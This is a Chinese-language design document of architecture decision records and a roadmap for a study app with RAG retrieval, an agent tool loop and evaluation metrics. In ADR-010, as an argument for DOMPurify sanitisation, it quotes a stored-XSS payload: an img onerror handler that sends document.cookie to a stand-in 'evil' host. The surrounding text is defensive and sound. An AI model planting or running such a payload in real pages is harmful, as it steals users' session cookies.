- **决策**：新建 `df_document`，**一行 = 一篇文档**，唯一键 `(user_id, source_name)`。`ingest_document` 在**同一事务**里写两张表：删旧 chunk → 插新 chunk → upsert 文档行。
- **理由**：
  1. **解析失败的文档在 chunk 表里不存在**。扫描版 PDF 转不出文字 → 0 个 chunk → 反推方案下它在列表里直接消失，用户传了文件却显示"没传"，而且无从得知失败原因。文档表能留一行 `status='failed'` + `error_message`。
  2. **列表是高频读**。一行一篇直接读，好过每次扫 1428 行做聚合；`chunk_count` / `token_count` 冗余在表上。
  3. **文档级属性无处安放**。状态、原始文件名、`content_hash`、将来的 `splitter_version` / `embedding_model` 都是**整篇共用**的，塞进 chunk 表等于每行重复 1428 份。
- **代价 / 实现约束**：
  - **两表必须同步**：重灌要更新 `chunk_count`/`token_count`/`updated_at`，删除要同事务删两表。这是一致性成本，换来的是"列表与检索永远一致"。
  - **冗余字段可能短暂不一致**：`chunk_count` 是冗余值，不是实时 count。以 `df_document_chunk` 为准，对不上就是 bug（回填脚本 `scripts/ingest/backfill_documents.py` 自带对账查询）。
  - **不改 `source_name` 语义**：它仍是文档身份，离线灌库是相对路径、上传是文件名。改语义要连带处理幂等键。
- **状态**：✅ 已实施（2026-11-17）。`models/document.py` + 迁移 `f1a321876db4` + `document_repo.upsert`（PG `ON CONFLICT DO UPDATE`）+ 回填 81 行。

---

### ADR-009 上传先做同步，不开后台任务

> 2026-11-17。"要不要直接上异步上传"被明确讨论过一次，结论是先同步。

- **背景**：上传一份资料要经过「解析 → 切分 → embedding → 写两张表」。16 KB / 40 分块的文件实测 **0.77 秒**，大 PDF 可能十几秒。要不要用 `BackgroundTasks` + 状态轮询？
- **决策**：**先同步**。请求等到入库完成才返回，响应体里带 `chunk_count` 等最终结果；`df_document.status` 的 `pending/processing/failed` 先留着不用。
- **理由**：
  1. **没到必须异步的线**。nginx 默认 `proxy_read_timeout` 60 秒，20 MB 上限下最坏十几秒，还有余量。
  2. **同步的体验更好**：传完立刻看到列表多一行、拿到真实 `chunk_count`，不用轮询、不用解释"处理中"。
  3. **异步的代价大半在前端和运维**：`BackgroundTasks` 是内存队列，进程重启任务丢失、`pending` 永久卡住；根治要引持久队列（Redis + RQ），那是阶段 2。前端还得加轮询 UI + 超时/失败态。
- **代价 / 实现约束**：
  - ⭐ **`async def` ≠ 异步响应**。上传接口是协程，但请求要等 `await` 全部结束才返回——0.77 秒的实测就是证据。协程省的是"别人的等待"，不是"自己的"。
  - 大文件会占住一个 worker 十几秒，并发时其他人变慢。单用户阶段可接受。
  - `parse_file` 是**同步函数**，几十秒的 PDF 解析会阻塞整个事件循环。解药是 `run_in_threadpool`，不是加协程。
- **转异步的触发条件**（满足任一）：① 单次处理超过 60 秒（放宽 20 MB 或 PDF 页数变多）② 部署公网并挂 nginx ③ 出现"用户嫌等太久"的真实反馈
- **转异步要改四处**：`POST` 立刻返回 `{status:'pending'}` / 文件不能在请求内删（要活到后台任务结束）/ 后台任务自己开 session（请求的 db 已关）/ 失败用**新事务**写 `failed`（主事务已回滚）
- **状态**：✅ 已决策并实施（2026-11-17）

---

### ADR-010 资料库：独立阅读视图 + markdown 必须过 DOMPurify

> 2026-11-18。第一版把原文塞进 `<pre>` 弹窗，被当场否掉——表格变成一排 `|`，粗体露出星号。

- **背景**：原文是 markdown（笔记本身、markitdown 转换结果）。第一版用 `<pre>` 原样输出，用户看到的是源码不是文档。改渲染之后还要定两件事：怎么渲染、在哪看。
- **决策**：
  1. **渲染**：`marked`（支持 GFM 表格/任务列表/删除线）+ **`DOMPurify` 清洗**，包在 `lib/markdown.js` 的 `renderMarkdown()`
  2. **位置**：`DocsView` 内部视图切换（列表 ↔ 阅读），正文 `max-width: 46rem`；**不做弹窗**
- **理由**：
  - ⭐ **XSS 是硬门槛**：marked 不做任何转义，而原文来自用户上传的文件。有人写 `<img src=x onerror="fetch('http://evil/'+document.cookie)">`，直接 `v-html` 就是存储型 XSS。DOMPurify 剥掉 `<script>` / `on*` 属性 / `javascript:` 链接。**这条不能省，也不能"先显示出来再说"**。
  - **弹窗不适合长文**：原文平均 6 KB、最大的上万字。840px 宽 × 84vh 高的弹窗里滚动，阅读体验极差；独立视图能给 46rem 行宽和完整排版。
  - **不引 vue-router**：项目用 `app.page` + `location.hash` 切页，加真路由要动外壳。组件内状态切换够用，代价是 URL 不变、刷新回列表。
- **代价 / 踩过的坑**：
  - bundle +85 KB（marked + dompurify）。要优化就动态 `import()`，只在进资料库时加载。
  - **`display:block` 的 table 不吃 `min-width:100%`**，宽度会塌回内容宽（试过 `max-content + min-width:100%` 也没用）。最终用标准 table 布局 + `width:100%`，宽表格靠单元格内 `break-word` 折行。
- **状态**：✅ 已实施（2026-11-18）

---

### ADR-011 检索放在图外，节点只负责拼 prompt

> 2026-11-18。RAG 的另一半：让 chat 能用上那 1428 条向量。

- **背景**：`df_document_chunk` 里躺着 1428 条向量，但 chat 完全不知道它们存在。问"checkpoint 和 df_message 有什么区别"，模型只能凭预训练知识答——而且会答得很像真的。
- **决策**：
  1. **检索在 `chat_stream` 里做，不在图内**：先 `retrieve(db, user_id, question)` 拿到 top-k，作为 `state["retrieved"]` 传给图
  2. **节点只做一件事**：`call_model` 把 `retrieved` 拼进 system prompt，别的不管
  3. **trace 在 `chat_stream` 写**：检索后写一条 `kind='rag'`，流结束后写一条 `kind='chat'`
- **理由**：
  - ⭐ **守住"agent 不碰 DB"**。检索节点要查 pgvector 就必须有 session；节点里一旦建 session，`agent/` 就没法脱离 FastAPI 单跑了（ARCH §3 铁律）。
  - **可单测**：`retrieve()` 是普通 async 函数，传 query 和 user_id 返回列表，不用搭图。
  - **事务边界清楚**：检索用请求级 session；trace 与投影用新 session（ADR-007 的规矩）。
- **代价**：
  - **每轮都检索**（连"你好"也查一次）。⭐ **实测 330~365ms**，其中约 300ms 是 embedding API 的往返，PG 查向量只要几毫秒。同一个问题重复问时这次 embedding 是纯浪费——将来做查询向量缓存有据可依。
  - **检索失败会拖垮整轮**：embedding API 挂了，对话就 502。要降级得 try/except 后走纯模型回答，现在不做。
- **实施结果**（2026-11-18）：
  - 5 问基线：相关问题 0.64~0.76、无关问题 0.24~0.33，中间是真空区 → 阈值定 **0.5**
  - Recall@4 = **4/4**；问"我笔记里记了几个实操坑"答出"4 个"并引用 `[2]`
  - 端到端 latency 330~365ms（含 embedding 往返）
- **状态**：✅ 已完成（2026-11-18）
- ⚠️ **状态更新（2026-11-26）：本 ADR 已被 ADR-012 取代。** 检索不再是"图外固定前置"，
  已改为模型可调用的工具（`RAG_PREPASS=0` 为默认）。旧链路保留为 `RAG_PREPASS=1` 的对照组，
  本节记录的是那条路的取舍与代价（每轮必查 330~365ms 的浪费就是这么暴露出来的）。

---

### ADR-012 检索从"前置流程"降级为"模型可调用的工具"（agentic RAG）

> 2026-11-26 落地。这一阶段真正的分界线，不是"有没有工具"，而是**模型能不能决定不查**。

- **背景**：ADR-011 的检索是"回答前必跑"——问"你好"也查一次、查不到也照样跑完管线。
  这不是 Agent，是"把检索结果塞进 prompt 的模板引擎"。整套 RAG（99.5% chunk R@6 那套）
  在这种形状下只是"更贵的 prompt 拼接器"。
- **决策**：
  1. 检索做成工具 `search_notes` / `fetch_chunk_context`，**模型自己决定查 0 次、1 次、3 次**；
  2. 默认链路 `RAG_PREPASS=0`；旧管线留作 `=1` 的对照组，不删（可 A/B）；
  3. 引用靠"工具箱按轮分配 `cite` + 编号写进正文开头"，**不靠模型自己数**（它数不对）。
- **理由**：
  - ⭐ **"不查"才是能力**：闲聊、常识题、澄清反问都不该付检索成本；
  - **可测**：工具是普通 async 函数，Mock 掉就能单测；每次调用写 `df_trace(kind='tool')`；
  - **上下文可控**：82 篇 / 1431 chunks 不可能全进 prompt，让模型按需取。
- **代价 / 已知问题**：
  - ⚠️ **指标口径必须重开**：旧 chunk R@6 = 95.0% 是 prepass 口径，**不许和新链路混比**
    （新链路下"检不检索"本身就是模型行为，分母都不一样了）；
  - ⚠️ **运维看板归零**：`/admin/metrics` 只聚合 `kind='rag'`，agent 模式写的是 `kind='tool'`，
    24h 窗口里看起来"没有检索请求"——是缺维度，不是故障；
  - 预算靠两道闸：`remaining_steps <= 2` 与 4 轮上限 → `fallback` 兜底话术。
    ⚠️ **这两道闸目前没有任何测试**（§11.4）。
- **状态**：✅ 已落地（2026-11-26，`RAG_PREPASS=0`）；评测（P5）⬜ 未开始。

---

### ADR-013 空间 = 记忆边界（`space_id` 贯穿，科目在空间之内）

> 2026-11-26。改之前"空间"只是对话的分类目录，改了之后它是**检索与记忆的作用域**。

- **背景**：语料是一个大池子，用户在一个空间里问"我的笔记怎么说"，检索会跨所有课程捞，
  计划、打卡、记忆也都糊在一起。对"按课程学"的产品来说这是错的。
- **决策**：
  1. **文档 / 分块 / 打卡 / 计划 / 记忆全部带 `space_id`**；检索链路每一段（向量召回 / 精排 / 改写 / 二级展开）都按空间过滤；
  2. **空间内新增"科目"**（`df_subject`）：打卡按科目而不是空间名 —— 一个空间（比如"大模型"）下有多个科目，
     拿空间名当科目会让统计口径全错；
  3. **记忆分三层作用域**：`global`（跨空间：身份/目标/偏好）/ `space`（本空间结论）/ `session`；
     作用域写进**工具名**（`remember_global` / `remember_space`）而不是参数，模型选工具但伪造不了层级。
- **理由**：
  - 检索不切空间 = 答非所问，且引用会指向别的课程；
  - 作用域写进工具名，是"少一个可填错的参数"的典型取舍（对照 ADR-012 的 `cite`）。
- **代价 / 已知问题**：
  - ⚠️ **4 张表的 `space_id` 没有外键**，删空间会留孤儿数据；UI 删除入口还没开，策略（禁删/级联/二次确认）**未定**；
  - ⚠️ **记忆写工具不 interrupt**（`remember_space` / `remember_global` 直接写库），
    与"改数据必须人工确认"的策略不一致 —— 待定项，见 §11.4。
- **状态**：✅ 已落地（2026-11-26）。

---

### ADR-014 BYOK：用户自带 Key，模型目录由 Key 决定

> 2026-11-26。"设置页"从一堆开关，变成真正能换模型的地方。

- **背景**：服务端默认 Key 有额度焦虑（`qwen3.7-plus` 走余额、`gte-rerank-v2` 是付费档），
  而用户可能自带额度；同时"有哪些模型可选"会随 Key / 供应商变化。
- **决策**：
  1. **Key 落库加密**：`df_user_setting.llm_api_key` 存 Fernet 密文，密钥由 `JWT_SECRET` 派生，**接口只回掩码**；
  2. **模型列表按 Key 实时拉**：`GET {base_url}/models`（实测 191 个）→ 搜索 → 勾选 → **显式确认** → 分组标签 `model_group`；
  3. ~~推理：设置页只管开关，档位在聊天框选~~ → **2026-11-27 已下线**（生成模型换 deepseek-v4.1-flash-1017，
     它不返回 `reasoning_content`；字段、接口、面板、迁移 `e1f2a3b4c5d6` 一并删净）；
  4. 检索改写、精排、Agent 生成**统一透传同一个用户 llm**（`build_chat_model` 工厂 + `AgentContext.llm`）。
- **理由**：
  - ⭐ **模型目录不能本地维护**：手工维护的"我的模型"表换 Key 就死（试过，已删表删代码）；
  - **Key 是密文不是明文**：数据库被拖走也不该直接泄露 Key（与 ADR-007 的"AI 真相 vs 展示投影"同一个谨慎度）。
- **代价**：
  - 每次进设置页都要打一次外部 `/models`（有缓存前是额外延迟）；
  - `JWT_SECRET` 一换，旧 Key 全部解不开 → 接口返回"解不开了，请重新填写"而不是 500。
- **状态**：✅ 已落地（2026-11-26）。

---

## 10. 第一阶段**不**做什么

| 不做 | 为什么 |
|---|---|
| ~~❌ 多租户权限体系~~ | **✅ 已完成**（2026-11-24：`df_user` + JWT 登录/注册 + 全站 Bearer + 租户隔离实测，见 §12）。原计划"先用 `X-User-Id` 头跑通"的阶段已结束，该头已废除 |
| ❌ **Redis / 任务队列** | 没有并发压力 |
| ❌ **限流 / 熔断 / 重试框架** | 先有需求再加 |
| ~~❌ 本地 Docker~~ | **✅ 已完成**（2026-11-14 compose 双容器 + 命名卷，一条命令拉起） |
| ~~❌ 前端工程化~~ | **✅ 已完成**（2026-11-13 迁 Vue3+Vite，`web/`） |
| ❌ **`worker.py` 的实际任务** | 文件都还没建，周报功能时再写 |
| ❌ **上传转异步 / 任务队列** | 最大文件实测 0.77 秒，远低于 nginx 60s 超时；见 ADR-009 |

**⭐⭐ 这些不是“不重要”，是“现在做会拖慢核心闭环”。核心闭环跑通后再加，每个都有明确的触发条件。**

## 11. 当前状态与路线图（2026-11-26 更新）

> ⭐ **RAG 阶段已于 2026-11-23 收口**。阶段复盘（含三处真实浪费与可执行规则）放在 Obsidian 笔记库：
> `E:\mjxstudy\DeepFocus项目\05_RAG评测阶段\RAG阶段复盘.md`（面试材料在同目录 `面试准备.md`）。
>
> ⭐ **Agent 阶段进行中（2026-11-27）**：工具 10 个 + 图 5 节点（死节点已删）+ 聊天内人工确认已落地，
> **但计划闭环只完成一半、P5 评测未开始** —— 缺口清单见 **§11.4**，那份清单比下面这些数字更该先看。

| 阶段 | 状态 |
|---|---|
| RAG（检索 + 生成 + 评测体系） | ✅ 完成（旧口径，见 §11.2 / §11.3） |
| **Agent（工具循环 + 人工确认 + 计划闭环）** | ⚠️ **进行中**，见 §11.4 |
| 上传 / 多租户 | 多租户 ✅（11-24）；上传状态机 ⬜ |
| 工程化 | 部分：幂等 / request_id / ruff ✅；CI ❌、业务层测试 0 条 |

### 11.1 已完成（截至 RAG 收口）

> ⚠️ **2026-11-26 后被超越的部分**：业务表已 **12 张**（+`df_user` / `df_subject` / `df_memory` / `df_user_setting`），
> 前端已 **11 个视图**（+Memory / Ops / Settings / Profile / Login）。下表保留 RAG 收口时的快照。

| 项 | 状态 |
|---|---|
| 七张业务表（space / conversation / message / study_record / trace / document / document_chunk） | ✅ |
| 空间 CRUD + 对话/消息 + 打卡 + 聊天 SSE | ✅ |
| 前端 Vue3 + Vite（6 页，接全部接口） | ✅ |
| 容器化：compose 双容器 + 命名卷 pgdata + 密钥挂载 | ✅ |
| ⭐ **RAG 入库管道**：多格式 → 切分 → 向量化 → 写两张表 | ✅ 81 篇 / 1428 分块 |
| ⭐ **资料库接口**：`GET` / `POST /documents` | ✅ 同名覆盖，幂等 |
| ⭐ **文档详情与删除**：`GET` / `DELETE /documents/{id}` | ✅ 两表同事务，无孤儿分块 |
| ⭐ **资料库前端**：markdown 渲染 + 独立阅读视图 + 搜索 + 行内删除 | ✅ |

### 11.2 RAG 关键指标（全部实测，不是估算）

**口径版本：v6.2（2026-11-23，73 条标注集 = 60 正 + 13 负；8 条题多证据 + 任一证据命中；按节回填默认开）**

> ⚠️ **两批题难度不同，必须分层看**（合并数字会被"简单题"稀释）：
> - **wave1 `rag-001~043`**（30 正）：迭代期按"已知难点"出的，多证据/术语鸿沟多 →
>   chunk R@6 **80.0%** / Coverage **71.9%** / AllHit **66.7%**
> - **wave2 `rag-044~073`**（30 正）：为覆盖未测笔记出的，一篇一题、单跳为主 →
>   chunk R@6 **93.3%** / Coverage **91.7%** / AllHit **90.0%**
> - 下表的合并数字 = 两批平均，**不要拿它跟单批比**

| 指标 | 值 | 验证脚本 |
|---|---|---|
| 语料规模 | 81 篇 / 1428 分块 / 51.5 万字符原文 | `check_splitter.py` |
| 切分粒度 | min 75 / p50 230 / p90 358 / max 451 token | `check_splitter.py` |
| 全量灌库 | 34 秒，143 个 embedding 请求 | `ingest_notes.py` |
| DashScope 批量上限 | **10 条**（11 条直接 400） | `check_embedding.py` |
| cl100k 估算偏差 | 整批高估 9.3%（纯中文 +21% / 纯代码 −17%） | `calibrate_tokenizer.py` |
| v3 → v4 token 用量 | 309,780 → 284,667（省 8%） | 两次全量灌库对比 |
| ⭐ **文档级 Recall@4** | **57/60 = 95.0%** | `check_retrieval.py`（73 条标注集，多文档题 `all()` 判定）|
| ⭐ **文档级 Recall@6** | **60/60 = 100%**（2026-11-25 精排后）| 同上 |
| 文档级 Top-1 | 55/60 = 91.7% | 同上 |
| ⭐ **chunk 级 Recall@4** | **52/60 = 86.7%** | 同上（60 条正样本全部有锚点）|
| ⭐ **chunk 级 Recall@6** | **57/60 = 95.0%** [86.3%, 98.3%] | 同上（**任一证据命中**即算）；2026-11-25 精排前是 52/60 = 86.7% |
| ⭐ **chunk 覆盖率 Coverage@6** | **91.2%** | 同上（平均「命中证据数 / 证据总数」）；精排前 82.4% |
| ⭐ **全证据命中率 AllHit@6** | **52/60 = 86.7%** [75.8%, 93.1%] | 同上（全部证据都进前 6 才算）；精排前 47/60 = 78.3% |
| chunk 级 Top-1 | 31/60 = 51.7% | 同上 |
| ⭐ **MRR@6** | **0.6553** | 同上（精排前 0.5947；回填不改变它，回填块追加在 top-6 之后、不参与排名）|
| 上下文精度 precision@6 | 72.2% | 同上（前 6 条里相关的占比） |
| ⭐ **连贯性 adjacency@6** | **29.7%** | 原始前 6 条排好后「序号连续」的相邻位置占比 —— **七成是断开的句子**（精排后略降 1.3pp：重排按语义相关性，会打散同篇相邻） |
| ⭐ **连贯性 adjacency（含回填）** | **58.7%** | 模型实际看到的上下文；回填+window=2 把连贯性从 31.0% 拉到 58.7% |
| 平均上下文条数 | 8.25 条 / 3183 字符 | 含按节回填(window=2)；全关是 6.00 条 / 2281 字符 |
| ⭐ **负样本过滤（跨领域）** | 5/5 召回 0 条 | 同上（红烧肉 / 天气这类） |
| 负样本过滤（域内没写） | **0/8** | 同上 —— **检索层不负责这件事**，见下方注意点 |
| 检索 latency | 330~365ms（~300ms 是 embedding 往返）| `df_trace.latency_ms` |

⭐ **指标口径的注意点**：
- **chunk 级 Recall 的演进是"先变严、再变好"**：
  94.7%（v1，19 条挑过的锚点）→ **70.0%**（v2/v3，30 条全量唯一，**下降是判据变严不是退步**）
  → 81.7%（v6，证据集 + 样本扩到 60）→ **86.7%**（v6.2，按节回填上线）→ **95.0%**（2026-11-25 精排上线）。
- **三个 chunk 口径必须一起看**：Recall（任一命中）≥ Coverage（平均覆盖率）≥ AllHit（全命中率）。
  单证据题上三者相等，所以历史数字可比；多证据题上它们分别回答"有没有材料 / 够不够 / 齐不齐"。
- **`@4` 和 `@6` 不能混着比**：`top_k=6` 是"多两个位置"，不是"排序变好"。所以 precision 也一起报。
- ⭐ **连贯性必须报双口径**（2026-11-23 新增）：`adjacency` 衡量"上下文是连续的一段还是碎片"。
  **原始检索只有 31.0%** —— 七成相邻位置是断开的，这是"回填前 chunk 召回 86.7%（现 95.0%）却答得散"的直接解释。
  回填+window=2 把它拉到 **58.7%**（+27.7pp），但**仍有近一半是碎片** —— 这是 P1「合并过短块重灌」没做的已知代价。
- **域内负样本的 0/8 不是 bug**：它的分数（0.556~0.675）与正样本（0.59~0.826）分布重叠，
  任何阈值都切不开；产品能力看答案层（声明率 12/13、编造来源 1/13）。
  ⚠️ 按节回填会**放大**这个已知问题：8 条域内负样本从 6 条噪音变 6~9 条。
- **回归门禁**：`uv run python scripts/eval/run_all.py` —— 对比 `eval/rag/baseline.json`，
  任一受判指标跌幅 > 2 个点即退出码 1；基线只能手动 `--update-baseline` 更新。
  ⚠️ 门禁口径**跟随 `RAG_SECTION_EXPAND`**：开着就用盲扩跑，否则线上开回填、门禁跑纯 top-6，会永远报退化。
- 完整的演进和"试过但否掉"的方案见 `eval/rag/results/reports/2026-11-21-ablation.md`（§九是本轮结论）。
- **本阶段复盘**（哪些投入是浪费、为什么停）在 Obsidian：
  `E:\mjxstudy\DeepFocus项目\05_RAG评测阶段\RAG阶段复盘.md`

### 11.3 生成层指标（2026-11-25 最新，精排上线后；RAGAS + LLM judge）

> ⭐ **当前值（两次独立运行，不是单轮）。** 精排上线后重测 73 题，RAGAS 连跑两轮：
>
> | 指标 | 第 1 轮 | 第 2 轮 | **两轮均值** | 精排前（单轮） |
> |---|---:|---:|---:|---:|
> | faithfulness | 0.8411 | 0.8349 | **0.8380** | 0.8304 |
> | answer_relevancy | 0.7813 | 0.7879 | **0.7846** | 0.7940 |
> | 要点覆盖 | — | — | **114/153 = 74.5%** | 114/153 = 74.5% |
> | 平均回答长度 | — | — | **736 字** | 656 字 |
>
> ⚠️ **同一份答案、同一个判分器，只重跑一次就差 ±0.6 点**（faithfulness −0.62、relevancy +0.66）。
> 而精排前后的差值只有 **+0.76 / −0.94 点** —— **≤ 单轮抖动，统计上不可区分**。
>
> ⭐ **结论：检索层 +8.3pp 是实的；生成层"没有可测变化"，不能说"变好"。**
> 以后报 RAGAS 数字必须带"跑几轮"，单轮数字不能用来支撑 ±1 点级别的结论。
> 原因：那 5 条被精排救回来的题，本来靠按节回填也能拿到足够上下文；要点覆盖又是机械关键词判据，粒度粗。
> 这和"回填"那次是同一个教训 —— **召回指标涨了，不代表答案变好**。

#### 2026-11-23 基线（精排前，留档对照）


> 口径：`audit_answers.py` **每道题开独立会话**（2026-11-22 修；之前 43 题挤一个会话，上下文会互相污染，
> 而且单题耗时随题号越滚越慢）。回答来自当前系统（k=6、按节回填开、当前 prompt）。
> **判分模型锁 `qwen4-max`**（`JUDGE_MODEL`），生成模型可独立更换 —— 换判分器等于换尺子，历史分数立刻不可比。

| 指标 | 值 | 说明 |
|---|---|---|
| faithfulness（整体 n=68） | **0.7181** | RAGAS 1 轮；回填关是 0.6981 |
| answer_relevancy | 0.7300 | 回填关是 0.7407 |
| 负样本「编造来源」 | **1/13** | 从 3/13 收紧下来 |
| 负样本「明确声明」 | 12/13 ≈ 92.3% | 判据分 fully / partial / none 三档 |
| 正样本答案要点覆盖 | **123/153 = 80.4%**（回填关 120/153 = 78.4%） | 机械判据，可重算；2026-11-23 补齐 11 条标注后重算 |
| 平均回答长度（正样本） | **1118 字** | **必须和 faithfulness 一起报**，见下；回填关是 1068 字 |

**历史基线**（换生成模型后不可比，留档备查）：v4-iso（11-22，43 条）faithfulness 0.6105、均长 1185 字。

⭐ **生成层口径的注意点**：
- **faithfulness 对回答长度极敏感**：正样本中「回答长度 vs faithfulness」相关系数 **−0.58**。
  11-20 那版平均 787 字 → 0.836；11-22 版 1185 字 → 0.733。**下降主要来自"回答变长"，不是质量崩塌。**
  所以报 faithfulness 必须同时报平均回答长度，否则会把"更啰嗦"误判成"更差"。
- ⭐ **换生成模型会伪造"提升"**：`qwen4-max` → `qwen3.7-plus`（省钱）后回答均长 1052 → 573 字（−45%），
  要点覆盖率反而更高。**分数会自己涨，但那是尺子敏感，不是答得更准。** 这就是判分模型必须拆开锁死的原因。
- **k 的对照实验**（同 prompt、同题集，只改 `RAG_TOP_K`）：k=4 → faith 0.5574、正样本 0.6791；
  k=6 → 0.6195、正样本 0.7581。**k=6 对生成层是正收益**，不要因为单看某个数字掉了就回滚。
- **judge 有方差**：同一批题单独跑和全量跑结论会不同，所以 `--repeat 3`，最终 verdict 取「3 轮全 PASS」。
- **机械层只做可疑标记**（`diag_verdict` 列），最终判定以 LLM judge 为准 ——
  机械规则判不了"角标是否真的支撑那句话"（`rag-021` 就被它误伤过）。
- 生成层**不进日常门禁**（每次几十到上百次 LLM 调用，成本高），改 prompt / 发版前手动跑 `--online`。
- ⚠️ **按节回填的真相**：它让检索 AllHit +11.7pp，但救回的 8 条题只有 **1 条**答案要点覆盖变好
  （`rag-012`：2/3 → 3/3），7 条持平、0 条变差；整体 78.4% → 80.4%，**+2.0 个百分点**。
  **检索指标涨 ≠ 用户感知变好**，详见 `ablation.md §9.4`。
  > 注：这句原本写的是"变好 0 条"，那是因为 8 条里有 4 条没标 `answer_points`、测不了。
  > 2026-11-23 补齐 11 条标注后重算，才看到那 1 条。**先确认"有没有度量"，再报"N 条没变"。**

### 11.4 Agent 阶段现状与缺口（2026-11-27 更新）

> 📌 **图**：`docs/agent-graph.mmd`（主图 + 题库子图；主图按
> `build_graph().get_graph()` 的拓扑维护，子图按 `agent/subgraphs/quiz/graph.py` 单独绘制，
> 不硬造"子图是聊天节点"的假边）。
>
> ```
>                      START
>                        │ 静态边
>                    dispatch
>                        │ Command
>                    chat_model ──要调工具──► tools ──静态边──► after_tools
>                        │                                     │
>                   收工 / 讲评轮                          继续查 ⤴ / 超预算 ▼
>                        ▼                                     ▼
>                  write_answer ──► accept ──通过──► END
>                                      ├──失败，修 1 次──► chat_model
>                                      └──仍失败──► fallback ──► END
>
> 题库子图（独立编译，不是主图节点）：
>   create_questions 工具 / HTTP → question_service
>       → START → plan →(Send 按题型)→ generate_type → validate → END
> ```
>
> 现在是 **7 个节点 / 12 条边 / 2 条静态边**（`START→dispatch`、`tools→after_tools`，其余全 `Command`；`accept` 连接 END / chat_model / fallback）。
> 题库子图单独编译，由 `question_service.generate_questions` 调用；它不在主图节点里，
> 但图底部单独画出来（`plan → generate_type → validate`），避免以后误以为题库是"聊天图里的一个节点"。
>
> **路由表**（谁在什么条件下把控制权交给谁）：
>
> | 从 | 条件 | 到 |
> |---|---|---|
> | `dispatch` | 总是 | `chat_model` |
> | `chat_model` | 本轮带 `quiz_feedback`（讲评轮） | `write_answer`（**不调工具**） |
> | `chat_model` | 模型选工具 | `tools` |
> | `chat_model` | 模型收工 | `write_answer` |
> | `after_tools` | `remaining_steps ≤ 2` 或 `tool_rounds ≥ 8` | `fallback` |
> | `after_tools` | 其他 | `chat_model`（继续查） |
> | `write_answer` / `fallback` | 总是 | `END` |
>
> ⚠️ `tools` 里挂着 **15 个工具**（含 2026-11-28 新增的 `create_questions`）。
> **2026-11-27 删掉了 `plan_model` 与 `approval` 两个死节点**（前者因 `mode` 恒为 `"chat"` 从未执行，后者无任何入边）——
> 图从此等于"真实可能走到的路径"，不再是设计稿。

> 这一节是**唯一可信的"Agent 做到哪了"**。别拿 `STATUS` 或旧版设计文档的顺序当进度。

**已落地（有证据）**

| 项 | 证据 |
|---|---|
| 图：**7 节点** / 12 条边 / 只有 2 条静态边 / 其余全走 `Command` | `build_graph().get_graph()` 导出；`scripts/precheck/check_graph_shape.py` **16/16 passed** |
| **决策层 = 结构化一步**（`thought` + 动作/收工），动作合成 `tool_calls` 交给原 `ToolNode` | `agent/react/{schema,step}.py`、`nodes.py::_model_step` |
| **过程可见**：每步推 SSE `thought`；收工由 `write_answer` 节点流式写正文 | `nodes/common.py::emit_thought`、`nodes/write_answer.py`；`API.md` §4.8 |
| 工具 15 个（检索 2 + 笔记 CRUD 4 + 统计 2 + 计划 3 + 记忆 3 + 出题 1） | `agent/tools/__init__.py::ALL_TOOLS` |
| **题库**：AI 从科目笔记出题 → 作答判分 → 错题本（掌握度 0~3 + 间隔复习 1/3/7/14/30/60 天） | `services/question_service.py`、`api/v1/questions.py`、`models/question.py`；`API.md` §2.6 |
| 工具留痕 `df_trace(kind='tool')` + 三态降级 | `services/agent/tool_trace.py`、`toolbox/base.py` |
| 人工确认（工具层 `interrupt`，approve / reject 两态） | `agent/tools/plan.py`；`GET /pending` + `POST /resume` |
| 引用：工具箱分配 `cite` + 编号写进正文 + 前端按 `cite` 匹配 | `toolbox/base.py::_alloc_cites`、`nodes.py::_merge_cited` |
| 空间 = 记忆边界（文档/分块/打卡/计划/记忆全带 `space_id`） | ADR-013 |
| **科目 = 主组织维度**（对话/资料/计划/打卡都带 `subject_id`；`GET /subjects/overview` 供侧栏计数） | 迁移 `f2a3b4c5d6e7`；`docs/API.md` §2.7 |
| 默认链路 agent 自主调工具（`RAG_PREPASS=0`） | `.env`；旧链路留 `=1` 对照 |
| 单测 79 条 | `pytest tests -q`（exit 0） |

**缺口（按严重度）**

| # | 缺口 | 证据 / 影响 |
|---|---|---|
| 1 | ~~计划闭环缺 `edit` 分支~~ | ✅ **2026-11-28 已补**：`resume` 支持 `decision="edit"` + `days`（用户改后的整份条目），工具层校验后直接落库、**不再调模型**；前端确认卡可就地改分钟数 |
| 2 | ~~`mode` 硬编码 / `plan_model` / `approval` 不可达~~ | ✅ **2026-11-27 已删干净**（`state.mode`、`revision_round`、两个节点、`conversation_service` 里的 `"mode": "chat"`）。"计划"= 工具 + 校验 + 确认卡，不是模式 |
| 3 | **两道预算闸零测试** | `remaining_steps` / `fallback` 在 `tests/` 里 **0 处引用**：4 轮上限和 `remaining_steps<=2` 从未被验证 |
| 4 | **记忆写工具绕过确认** | `remember_space` / `remember_global` 直接写库不 interrupt，与"改数据必须确认"策略冲突（待定） |
| 5 | **`P5` 评测为 0** | `eval/agent/` 不存在；旧 chunk R@6 95.0% **不可比**（口径重开） |
| 6 | **工具流水前端看不到** | `AGENT.md` §6.3 待定项：调试与演示都缺"模型调了什么"的可见性 |
| 7 | **运维看板缺 `kind='tool'`** | `trace_repo.py` 只聚合 `kind='rag'`；切 agent 后 24h 窗口看起来"没数据" |
| 8 | **空间删除无策略** | 4 张表 `space_id` 无外键；`DELETE /spaces/{id}` 存在但 UI 未开 → 删了会留孤儿 |

**所以下一步的顺序**：先补 1 / 2 / 3（闭环与安全闸），再 5（评测），最后 6 / 7 / 8（可观测性与运维）。
先去跑评测 = 在一个"改不动、保险丝没测过"的系统上测空转。

### 11.5 下一步（按顺序）

| 步 | 做什么 | 为什么现在做 |
|---|---|---|
| 1 | ~~⭐ **检索节点**：提问向量 → top-k chunk → 注入 chat prompt（→ ADR-011）~~ | RAG 的另一半 | ✅ 2026-11-18
| 2 | ~~**trace 落库**：检索的 chunk+分数写 `df_trace`（`kind=rag`）~~ | 评估体系的数据来源 | ✅ 2026-11-18
| 3 | ~~**评估体系**：20~30 个问答对标注 → Recall@k / MRR~~ | 星辰说的面试必问点② | ✅ 2026-11-18（36 条，**文档级** Recall@4 93.5%，口径见下）|
| 4 | ~~**检索降级**：`search()` 包 `try/except`；失败走纯模型回答 + trace 记 `status=degraded` + 前端提示，**不发伪造 sources**；必须与「检索正常但零召回」区分开~~ | 演示时 API 抖动就 500，风险最实 | ✅ 2026-11-19 |
| 5 | ~~**标注集标准化 + 补锚点**~~：`eval/rag/datasets/rag-cases-v1.jsonl`，36 条补 `id`/`query_type`/`difficulty`/`irrelevant`；14 条填锚点 + `answer_points`；负样本带 `expected_behavior` | 结构一次定死 | ✅ 2026-11-19（28 条待补锚点） |
